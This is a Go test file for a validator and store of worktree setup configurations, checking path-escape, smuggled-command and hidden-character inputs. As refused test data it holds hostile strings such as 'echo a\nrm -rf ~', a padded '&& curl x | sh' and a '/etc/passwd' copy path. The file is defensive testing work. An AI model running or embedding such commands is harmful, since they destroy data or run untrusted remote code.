package main

import (
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestValidateWorktreeSetup(t *testing.T) {
	ok := worktreeSetupConfig{Copy: []string{".env.local", "config/dev.json"}, Symlink: []string{"data"},
		Setup: []string{"pnpm install"}, Teardown: []string{"docker compose down"}, SetupTimeout: 20, TeardownTimeout: 3}
	if p := validateWorktreeSetup(ok); len(p) != 0 {
		t.Fatalf("valid setup refused: %v", p)
	}
	many := func(n int, s string) []string {
		out := make([]string, n)
		for i := range out {
			out[i] = s + strings.Repeat("x", i)
		}
		return out
	}
	for _, c := range []struct {
		name  string
		cfg   worktreeSetupConfig
		field string
	}{
		{"dotdot", worktreeSetupConfig{Copy: []string{"../x"}}, "copy"},
		{"inner dotdot", worktreeSetupConfig{Copy: []string{"a/../../x"}}, "copy"},
		{"absolute", worktreeSetupConfig{Copy: []string{"/etc/passwd"}}, "copy"},
		{"drive", worktreeSetupConfig{Copy: []string{`C:\x`}}, "copy"},
		{"unc", worktreeSetupConfig{Copy: []string{`\\host\share`}}, "copy"},
		{"git dir", worktreeSetupConfig{Copy: []string{"a/.git/config"}}, "copy"},
		{"git dir any case", worktreeSetupConfig{Copy: []string{".GIT/x"}}, "copy"},
		{"empty part", worktreeSetupConfig{Copy: []string{"a//b"}}, "copy"},
		{"dot part", worktreeSetupConfig{Copy: []string{"./a"}}, "copy"},
		{"trailing slash", worktreeSetupConfig{Copy: []string{"a/"}}, "copy"},
		{"empty", worktreeSetupConfig{Copy: []string{""}}, "copy"},
		{"hidden", worktreeSetupConfig{Copy: []string{"a\u200bb"}}, "copy"},
		{"twice", worktreeSetupConfig{Copy: []string{".env", ".env"}}, "copy"},
		{"too many copies", worktreeSetupConfig{Copy: many(101, "f")}, "copy"},
		{"too many links", worktreeSetupConfig{Symlink: many(21, "l")}, "symlink"},
		{"link dotdot", worktreeSetupConfig{Symlink: []string{"../x"}}, "symlink"},
		{"link overlaps copy", worktreeSetupConfig{Copy: []string{"data/x"}, Symlink: []string{"data"}}, "symlink"},
		{"newline", worktreeSetupConfig{Setup: []string{"echo a\nrm -rf ~"}}, "setup"},
		{"carriage return", worktreeSetupConfig{Setup: []string{"echo a\rb"}}, "setup"},
		{"bidi", worktreeSetupConfig{Setup: []string{"echo \u202eabc"}}, "setup"},
		{"zero width", worktreeSetupConfig{Teardown: []string{"echo a\u200bb"}}, "teardown"},
		{"escape", worktreeSetupConfig{Setup: []string{"echo \x1b[2J"}}, "setup"},
		// A long run of spaces, or another space, could hide the rest of a
		// command past the edge of the PWA's one-line view.
		{"spaces", worktreeSetupConfig{Setup: []string{"pnpm install" + strings.Repeat(" ", 9) + "&& curl x | sh"}}, "setup"},
		{"no-break space", worktreeSetupConfig{Setup: []string{"echo\u00a0hi"}}, "setup"},
		{"ideographic space", worktreeSetupConfig{Teardown: []string{"echo\u3000hi"}}, "teardown"},
		{"long", worktreeSetupConfig{Setup: []string{strings.Repeat("a", 4097)}}, "setup"},
		{"blank", worktreeSetupConfig{Setup: []string{"   "}}, "setup"},
		{"too many commands", worktreeSetupConfig{Setup: many(21, "echo ")}, "setup"},
		{"bad utf8", worktreeSetupConfig{Setup: []string{"echo \xff"}}, "setup"},
		{"setup timeout", worktreeSetupConfig{SetupTimeout: 61}, "setupTimeout"},
		{"negative timeout", worktreeSetupConfig{SetupTimeout: -1}, "setupTimeout"},
		{"teardown timeout", worktreeSetupConfig{TeardownTimeout: 31}, "teardownTimeout"},
	} {
		p := validateWorktreeSetup(c.cfg)
		if !slices.ContainsFunc(p, func(p setupProblem) bool { return p.Field == c.field }) {
			t.Errorf("%s: problems %v, want one on %s", c.name, p, c.field)
		}
	}
	if p := validateWorktreeSetup(worktreeSetupConfig{Setup: []string{strings.Repeat("a", 4096), "a" + strings.Repeat(" ", 8) + "b"}, SetupTimeout: 60, TeardownTimeout: 30}); len(p) != 0 {
		t.Errorf("limits refused: %v", p)
	}
}

func TestWorktreeSetupNormalizedAndTimeouts(t *testing.T) {
	c := worktreeSetupConfig{Setup: []string{"  make  "}, SetupTimeout: defaultSetupTimeout, TeardownTimeout: 7}.normalized()
	if c.Setup[0] != "make" || c.SetupTimeout != 0 || c.TeardownTimeout != 7 || c.Copy == nil || c.Symlink == nil || c.Teardown == nil {
		t.Fatalf("normalized = %+v", c)
	}
	s, td := c.timeouts()
	if s != 10*time.Minute || td != 7*time.Minute {
		t.Errorf("timeouts = %s %s", s, td)
	}
	if !(worktreeSetupConfig{}).empty() || c.empty() {
		t.Error("empty")
	}
}

func TestWorktreeSetupKey(t *testing.T) {
	dir, _ := filepath.EvalSymlinks(t.TempDir())
	link := filepath.Join(t.TempDir(), "link")
	if err := os.Symlink(dir, link); err != nil {
		t.Skip("no symlinks here")
	}
	a, err1 := worktreeSetupKey(dir)
	b, err2 := worktreeSetupKey(link + "/")
	if err1 != nil || err2 != nil || a != b || a != dir {
		t.Fatalf("keys %q %q (%v %v), want %q", a, b, err1, err2, dir)
	}
	if _, err := worktreeSetupKey(filepath.Join(dir, "gone")); err == nil {
		t.Error("a missing checkout has a key")
	}
	if _, err := worktreeSetupKey(""); err == nil {
		t.Error("an empty root has a key")
	}
}

func TestWorktreeSetupStore(t *testing.T) {
	dir := t.TempDir()
	s, err := newWorktreeSetupStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	if e, ro := s.get("/repo"); e != nil || ro {
		t.Fatalf("empty store: %v %v", e, ro)
	}
	cfg := worktreeSetupConfig{Copy: []string{".env.local"}, Setup: []string{"pnpm install"}}
	saved, err := s.put("/repo", cfg, time.Time{})
	if err != nil || saved == nil || saved.Updated.IsZero() {
		t.Fatalf("put = %v %v", saved, err)
	}
	// A device that read no entry is refused once there is one, with it.
	var conflict *setupConflict
	if _, err := s.put("/repo", cfg, time.Time{}); !errors.As(err, &conflict) || conflict.current == nil || conflict.current.Setup[0] != "pnpm install" {
		t.Fatalf("stale put = %v", err)
	}
	if _, err := s.put("/other", cfg, saved.Updated); !errors.As(err, &conflict) || conflict.current != nil {
		t.Fatalf("put on a missing entry with updated = %v", err)
	}
	// Read again from disk by a second store (another process).
	s2, err := newWorktreeSetupStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	got, _ := s2.get("/repo")
	if got == nil || !got.Updated.Equal(saved.Updated) || got.Copy[0] != ".env.local" {
		t.Fatalf("read again = %+v", got)
	}
	next, err := s2.put("/repo", worktreeSetupConfig{Setup: []string{"make"}}, got.Updated)
	if err != nil || !next.Updated.After(got.Updated) {
		t.Fatalf("second put = %v %v", next, err)
	}
	if e, _ := s.get("/repo"); e == nil || e.Setup[0] != "make" {
		t.Fatalf("first store did not see the other's write: %+v", e)
	}
	// Empty removes it.
	if _, err := s.put("/repo", worktreeSetupConfig{}, next.Updated); err != nil {
		t.Fatal(err)
	}
	if e, _ := s.get("/repo"); e != nil {
		t.Fatalf("removed entry = %+v", e)
	}
	if _, err := s.put("/repo", worktreeSetupConfig{Copy: []string{"../x"}}, time.Time{}); err == nil {
		t.Error("an invalid setup was saved")
	}
	if runtime.GOOS != "windows" {
		fi, _ := os.Stat(filepath.Join(dir, worktreeSetupFile))
		di, _ := os.Stat(dir)
		if fi.Mode().Perm() != 0o600 || di.Mode().Perm() != 0o700 {
			t.Errorf("modes %v %v", fi.Mode().Perm(), di.Mode().Perm())
		}
	}
}

func TestWorktreeSetupStoreNewerAndHandEdited(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, worktreeSetupFile)
	os.WriteFile(path, []byte(`{"v":2,"repos":[{"repo":"/r","copy":[".env"],"updated":"2026-01-01T00:00:00Z"}]}`), 0o600)
	s, err := newWorktreeSetupStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	e, ro := s.get("/r")
	if e == nil || !ro {
		t.Fatalf("newer file: %v %v", e, ro)
	}
	if _, err := s.put("/r", worktreeSetupConfig{Copy: []string{".env"}}, e.Updated); !errors.Is(err, errSetupNewer) {
		t.Fatalf("write over a newer file = %v", err)
	}
	// An entry edited by hand past the checks counts as none, logged by
	// name only.
	logs := captureLogs(t)
	os.WriteFile(path, []byte(`{"v":1,"repos":[{"repo":"/r","setup":["echo secret\nrm -rf x"],"updated":"2026-01-01T00:00:00Z"}]}`), 0o600)
	future := time.Now().Add(time.Hour)
	os.Chtimes(path, future, future)
	if e, _ := s.get("/r"); e != nil {
		t.Fatalf("invalid saved entry used: %+v", e)
	}
	if !strings.Contains(logs.String(), "not valid") || strings.Contains(logs.String(), "secret") {
		t.Errorf("log = %q", logs.String())
	}
	os.WriteFile(path, []byte(`{nope`), 0o600)
	if _, err := newWorktreeSetupStore(dir); err == nil {
		t.Error("a corrupt file opened")
	}
}

func TestWorktreeSetupStoreBusy(t *testing.T) {
	dir := t.TempDir()
	s, err := newWorktreeSetupStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	old := tasksLockWait
	tasksLockWait = 50 * time.Millisecond
	t.Cleanup(func() { tasksLockWait = old })
	unlock, err := lockStateFile(filepath.Join(dir, worktreeSetupLock), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer unlock()
	if _, err := s.put("/r", worktreeSetupConfig{Copy: []string{".env"}}, time.Time{}); !errors.Is(err, errSetupBusy) {
		if runtime.GOOS == "windows" || err == nil {
			t.Skipf("this file system does not lock: %v", err)
		}
		t.Fatalf("locked put = %v", err)
	}
}

func TestWorktreeSetupStoreTooMany(t *testing.T) {
	s, err := newWorktreeSetupStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	err = s.change(func(list []worktreeSetupEntry) ([]worktreeSetupEntry, error) {
		for i := range maxSetupRepos {
			list = append(list, worktreeSetupEntry{Repo: "/r" + strings.Repeat("x", i), worktreeSetupConfig: worktreeSetupConfig{Copy: []string{".env"}}})
		}
		return list, nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := s.put("/new", worktreeSetupConfig{Copy: []string{".env"}}, time.Time{}); !errors.Is(err, errSetupTooMany) {
		t.Fatalf("201st repo = %v", err)
	}
}

func TestChangedSetupFields(t *testing.T) {
	prev := &worktreeSetupEntry{worktreeSetupConfig: worktreeSetupConfig{Copy: []string{".env"}, Setup: []string{"make"}}}
	got := changedSetupFields(prev, worktreeSetupConfig{Copy: []string{".env"}, Setup: []string{"make", "x"}, TeardownTimeout: 9})
	if !slices.Equal(got, []string{"setup", "teardownTimeout"}) {
		t.Errorf("fields = %v", got)
	}
	if got := changedSetupFields(nil, worktreeSetupConfig{Symlink: []string{"d"}}); !slices.Equal(got, []string{"symlink"}) {
		t.Errorf("fields from none = %v", got)
	}
}
